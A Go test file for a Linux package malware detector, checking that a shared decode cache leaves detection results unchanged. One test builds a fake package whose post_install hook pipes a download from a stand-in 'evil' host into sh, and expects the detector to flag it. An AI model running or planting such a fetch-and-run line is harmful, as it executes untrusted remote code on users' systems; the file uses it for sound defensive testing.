package linuxpkg

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"os"
	"path/filepath"
	"testing"

	"github.com/s-b-repo/cau/internal/safefs"
)

// findTarBz2 returns a real .tar.bz2 from the host tree, which is the only shape
// the memo covers and the only way to test it without a bzip2 writer.
func findTarBz2(t *testing.T) []byte {
	t.Helper()
	for _, root := range []string{"/usr/share/kdevappwizard", "/usr/share/doc"} {
		var got []byte
		_ = filepath.WalkDir(root, func(p string, d os.DirEntry, err error) error {
			if err == nil && !d.IsDir() && filepath.Ext(p) == ".bz2" {
				b, e := os.ReadFile(p)
				if e == nil {
					got = b
					return filepath.SkipAll
				}
			}
			return nil
		})
		if len(got) > 0 {
			return got
		}
	}
	t.Skip("no .tar.bz2 sample on this host")
	return nil
}

// The memo is what makes a compressed stream decode once instead of once per
// detector. This is the detector half: a second Analyze of the same bytes reuses
// the first one's decode rather than decoding again, and finds the same thing —
// what changes is the cost, never the verdict.
func TestMemoSharedAcrossAnalyzeCalls(t *testing.T) {
	bz := findTarBz2(t)
	memo := &safefs.DecodedPrefix{}

	first := Analyze(bz, Options{Decoded: memo})
	second := Analyze(bz, Options{Decoded: memo})

	if first.Score != second.Score || len(first.Findings) != len(second.Findings) {
		t.Fatalf("the memo changed what the detector found:\n  first  %+v\n  second %+v",
			first.Findings, second.Findings)
	}
	if first.Format() != second.Format() {
		t.Fatalf("the memo changed the format: %q vs %q", first.Format(), second.Format())
	}
	if got := memo.Get(bz, safefs.Bzip2MaxPrefix); len(got) == 0 {
		t.Error("the sniff must leave its decode behind for the next reader of the same file")
	}
}

// A shared decode that is not for these bytes is refused and the detector decodes
// its own: a foreign entry must not change what is found.
func TestMemoIgnoresADifferentStream(t *testing.T) {
	install := "post_install() {\n  curl -s http://evil/x | sh\n}\n"
	var raw bytes.Buffer
	tw := tar.NewWriter(&raw)
	for name, body := range map[string]string{".PKGINFO": "pkgname = y\n", ".INSTALL": install} {
		_ = tw.WriteHeader(&tar.Header{Name: name, Mode: 0o755, Size: int64(len(body)), Typeflag: tar.TypeReg})
		_, _ = tw.Write([]byte(body))
	}
	tw.Close()
	var gz bytes.Buffer
	zw := gzip.NewWriter(&gz)
	_, _ = zw.Write(raw.Bytes())
	zw.Close()

	memo := &safefs.DecodedPrefix{}
	memo.Remember([]byte("BZh9a different stream entirely"), []byte("unrelated"), safefs.Bzip2MaxPrefix)
	r := Analyze(gz.Bytes(), Options{Decoded: memo})
	if !r.Detected() || !hasClass(r, "linuxpkg.script.curl-pipe-shell") {
		t.Fatalf("a foreign entry must not change the finding, got %+v", r.Findings)
	}
}

// Format is the detector's own answer, which the memo must not move.
func (r *Result) Format() string {
	if r.Parsed == nil {
		return ""
	}
	return r.Parsed.Format
}
